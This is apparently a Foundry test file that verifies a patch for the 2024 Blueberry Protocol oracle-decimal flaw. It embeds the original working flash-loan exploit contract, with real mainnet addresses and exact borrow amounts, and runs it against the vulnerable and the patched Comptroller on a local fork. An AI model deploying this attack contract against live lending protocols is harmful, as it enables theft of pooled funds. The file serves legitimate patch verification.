// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the Blueberry Protocol (Feb 2024) oracle decimal mismatch.
//
// The fix (patch/fix.diff): the Comptroller reads every price it multiplies by a
// balance through getNormalizedUnderlyingPrice(), which scales the oracle's 18-decimal
// USD price by 10**(18 - underlyingDecimals) (the scaling Blueberry's
// PriceOracleProxyUSD applies). The patched runtime in patch/runtime/<address>.hex is
// the patched source (patch/src/...) compiled with the on-chain contract's exact
// compiler settings; it is built by crypto-training's scripts/build-poc-patch.mjs and
// is the same code the EVM Playground runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2024-02-BlueberryProtocol_exp --match-path test/BlueberryProtocol_patch.sol -vv

interface IComptrollerP {
    function enterMarkets(address[] calldata bTokens) external returns (uint256[] memory);
    function getAccountLiquidity(address account) external view returns (uint256, uint256, uint256);
    function getHypotheticalAccountLiquidity(address account, address bTokenModify, uint256 redeemTokens, uint256 borrowAmount)
        external
        view
        returns (uint256, uint256, uint256);
}

interface IBTokenP {
    function mint(uint256 mintAmount) external returns (uint256);
    function borrow(uint256 borrowAmount) external returns (uint256);
    function borrowBalanceStored(address account) external view returns (uint256);
}

IComptrollerP constant COMPTROLLER = IComptrollerP(0xfFadB0bbA4379dFAbFB20CA6823F6EC439429ec2);
WETH9 constant WETH_ = WETH9(payable(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2));
IERC20 constant OHM_ = IERC20(0x64aa3364F17a4D01c6f1751Fd97C2BD3D7e7f1D5);
IERC20 constant USDC_ = IERC20(0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48);
IERC20 constant WBTC_ = IERC20(0x2260FAC5E5542a773Aa44fBCfeDf7C193bc2C599);
IBTokenP constant B_WETH = IBTokenP(0x643d448CEa0D3616F0b32E3718F563b164e7eDd2);
IBTokenP constant B_OHM = IBTokenP(0x08830038A6097C10f4A814274d5A68E64648d91c);
IBTokenP constant B_USDC = IBTokenP(0x649127D0800a8c68290129F091564aD2F1D62De1);
IBTokenP constant B_WBTC = IBTokenP(0xE61ad5B0E40c856E6C193120Bd3fa28A432911B6);
IBalancerVault constant BALANCER = IBalancerVault(0xBA12222222228d8Ba445958a75a0704d566BF2C8);
Uni_Router_V3 constant UNI_ROUTER = Uni_Router_V3(0xE592427A0AEce92De3Edee1F18E0157C05861564);

/// The DeFiHackLabs attack from test/BlueberryProtocol_exp.sol, moved into its own
/// contract so it can run against both versions.
contract BlueberryAttacker {
    function run() external payable {
        WETH_.deposit{value: msg.value}();
        WETH_.approve(address(B_WETH), type(uint256).max);
        OHM_.approve(address(UNI_ROUTER), type(uint256).max);
        address[] memory tokens = new address[](1);
        tokens[0] = address(WETH_);
        uint256[] memory amounts = new uint256[](1);
        amounts[0] = 1_000_000_000_000_000_000;
        BALANCER.flashLoan(address(this), tokens, amounts, new bytes(1));
    }

    function receiveFlashLoan(IERC20[] memory, uint256[] memory, uint256[] memory, bytes memory) external {
        address[] memory tokenList = new address[](1);
        tokenList[0] = address(B_WETH);
        COMPTROLLER.enterMarkets(tokenList);
        B_WETH.mint(1_000_000_000_000_000_000);
        B_OHM.borrow(8_616_071_267_266);
        B_USDC.borrow(913_262_603_416);
        B_WBTC.borrow(686_690_100);
        Uni_Router_V3.ExactOutputSingleParams memory params = Uni_Router_V3.ExactOutputSingleParams({
            tokenIn: address(OHM_),
            tokenOut: address(WETH_),
            fee: 3000,
            recipient: address(this),
            deadline: type(uint256).max,
            amountOut: 999_999_999_999_999_999,
            amountInMaximum: type(uint256).max,
            sqrtPriceLimitX96: 0
        });
        UNI_ROUTER.exactOutputSingle(params);
        WETH_.transfer(address(BALANCER), 1_000_000_000_000_000_000);
    }

    receive() external payable {}
}

contract BlueberryProtocolPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xffadb0bba4379dfabfb20ca6823f6ec439429ec2.hex";
    uint256 constant DUST = 9997; // the PoC's vm.deal(0.000000000000009997 ether)

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 19_287_289 - 1);
        vm.label(address(COMPTROLLER), "Comptroller");
        vm.label(address(B_WETH), "bWETH");
        vm.label(address(B_OHM), "bOHM");
        vm.label(address(B_USDC), "bUSDC");
        vm.label(address(B_WBTC), "bWBTC");
    }

    function _applyPatch() internal {
        vm.etch(address(COMPTROLLER), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
        _restoreTokenDecimals();
    }

    /// anvil_state.json is a sparse dump of the slots the original attack touched. The
    /// attack never called decimals(), so two decimals slots the fix reads are missing and
    /// would read as 0. Write back their real mainnet values at block 19,287,288 (the same
    /// values patch.json's storageOverrides gives the Playground; read with `cast storage`
    /// against an archive node): WETH9 slot 2 (`uint8 public decimals = 18`) and the USDC
    /// proxy's slot 6 (FiatTokenV1 `decimals` = 6). OHM's decimals is an immutable and
    /// WBTC's packed slot 5 is already in the dump.
    function _restoreTokenDecimals() internal {
        vm.store(address(WETH_), bytes32(uint256(2)), bytes32(uint256(18)));
        vm.store(address(USDC_), bytes32(uint256(6)), bytes32(uint256(6)));
    }

    function _newAttacker() internal returns (BlueberryAttacker a) {
        a = new BlueberryAttacker{salt: bytes32(uint256(0xb1be))}();
        vm.label(address(a), "BlueberryAttacker");
        vm.deal(address(this), DUST);
    }

    /// Control: the unpatched Comptroller lets ~1 WETH of collateral borrow ~$1.376M.
    function test_vulnerable_undercollateralizedBorrowDrainsMarkets() public {
        uint256 usdcPool = USDC_.balanceOf(address(B_USDC));
        BlueberryAttacker a = _newAttacker();
        a.run{value: DUST}();
        emit log_named_decimal_uint("vulnerable: attacker OHM", OHM_.balanceOf(address(a)), 9);
        emit log_named_decimal_uint("vulnerable: attacker USDC", USDC_.balanceOf(address(a)), 6);
        emit log_named_decimal_uint("vulnerable: attacker WBTC", WBTC_.balanceOf(address(a)), 8);
        emit log_named_decimal_uint("vulnerable: bUSDC cash lost", usdcPool - USDC_.balanceOf(address(B_USDC)), 6);
        assertEq(USDC_.balanceOf(address(a)), 913_262_603_416, "USDC drained");
        assertEq(WBTC_.balanceOf(address(a)), 686_690_100, "WBTC drained");
        assertGt(OHM_.balanceOf(address(a)), 8_000e9, "OHM drained");
    }

    /// The patched Comptroller: the first borrow fails the liquidity check, nothing leaves.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 ohmPool = OHM_.balanceOf(address(B_OHM));
        uint256 usdcPool = USDC_.balanceOf(address(B_USDC));
        uint256 wbtcPool = WBTC_.balanceOf(address(B_WBTC));
        BlueberryAttacker a = _newAttacker();

        vm.expectRevert(bytes("insufficient liquidity"));
        a.run{value: DUST}();

        emit log_named_decimal_uint("patched: bOHM cash", OHM_.balanceOf(address(B_OHM)), 9);
        emit log_named_decimal_uint("patched: bUSDC cash", USDC_.balanceOf(address(B_USDC)), 6);
        emit log_named_decimal_uint("patched: bWBTC cash", WBTC_.balanceOf(address(B_WBTC)), 8);
        assertEq(OHM_.balanceOf(address(B_OHM)), ohmPool, "bOHM keeps its OHM");
        assertEq(USDC_.balanceOf(address(B_USDC)), usdcPool, "bUSDC keeps its USDC");
        assertEq(WBTC_.balanceOf(address(B_WBTC)), wbtcPool, "bWBTC keeps its WBTC");
        assertEq(USDC_.balanceOf(address(a)), 0, "attacker got no USDC");
        assertEq(OHM_.balanceOf(address(a)), 0, "attacker got no OHM");
        assertEq(WBTC_.balanceOf(address(a)), 0, "attacker got no WBTC");
    }

    /// The patch keeps lending working: 1 WETH of collateral borrows USDC up to its real
    /// USD value (collateral factor applied), and one USDC past that limit is refused.
    function test_patched_borrowUpToRealCollateralValue() public {
        _applyPatch();
        address alice = makeAddr("alice");
        vm.deal(alice, 1 ether);
        vm.startPrank(alice);
        WETH_.deposit{value: 1 ether}();
        WETH_.approve(address(B_WETH), type(uint256).max);
        address[] memory m = new address[](1);
        m[0] = address(B_WETH);
        COMPTROLLER.enterMarkets(m);
        assertEq(B_WETH.mint(1 ether), 0, "mint ok");

        (, uint256 liquidity, uint256 shortfall) = COMPTROLLER.getAccountLiquidity(alice);
        emit log_named_decimal_uint("patched: borrowing power of 1 WETH (USD)", liquidity, 18);
        assertEq(shortfall, 0);
        // 1 WETH is ~$2,982; the borrowing power must be a realistic USD figure.
        assertGt(liquidity, 1_000e18, "1 WETH can back more than $1,000");
        assertLt(liquidity, 2_982e18, "and less than its full value");

        // Borrow 1,000 USDC (6 decimals): valued at ~$1,000 of debt, not ~$0.000000001.
        assertEq(B_USDC.borrow(1_000e6), 0, "honest borrow ok");
        assertEq(USDC_.balanceOf(alice), 1_000e6);
        (, uint256 liquidityAfter,) = COMPTROLLER.getAccountLiquidity(alice);
        emit log_named_decimal_uint("patched: borrowing power after 1,000 USDC", liquidityAfter, 18);
        assertApproxEqRel(liquidity - liquidityAfter, 1_000e18, 0.001e18, "USDC debt valued at ~$1,000");

        // Borrowing past the remaining limit is refused.
        uint256 tooMuch = liquidityAfter / 1e12 + 10e6; // remaining USD in 6-dec USDC, plus $10
        vm.expectRevert(bytes("insufficient liquidity"));
        B_USDC.borrow(tooMuch);
        vm.stopPrank();
    }

    /// The liquidity check now values the attack's 8,616 OHM borrow at its real USD price:
    /// 1 WETH of collateral leaves a shortfall of ~$108k instead of a surplus.
    function test_patched_ohmBorrowValuedAtRealPrice() public {
        _applyPatch();
        address bob = makeAddr("bob");
        vm.deal(bob, 1 ether);
        vm.startPrank(bob);
        WETH_.deposit{value: 1 ether}();
        WETH_.approve(address(B_WETH), type(uint256).max);
        // borrowAllowed() adds the borrowed market to the account first; do the same so
        // the hypothetical check includes bOHM.
        address[] memory m = new address[](2);
        m[0] = address(B_WETH);
        m[1] = address(B_OHM);
        COMPTROLLER.enterMarkets(m);
        assertEq(B_WETH.mint(1 ether), 0, "mint ok");
        vm.stopPrank();

        (, uint256 liquidity, uint256 shortfall) =
            COMPTROLLER.getHypotheticalAccountLiquidity(bob, address(B_OHM), 0, 8_616_071_267_266);
        emit log_named_decimal_uint("patched: liquidity if bob borrows 8,616 OHM (USD)", liquidity, 18);
        emit log_named_decimal_uint("patched: shortfall if bob borrows 8,616 OHM (USD)", shortfall, 18);
        assertEq(liquidity, 0);
        assertGt(shortfall, 100_000e18, "OHM debt valued at > $100k");
    }
}
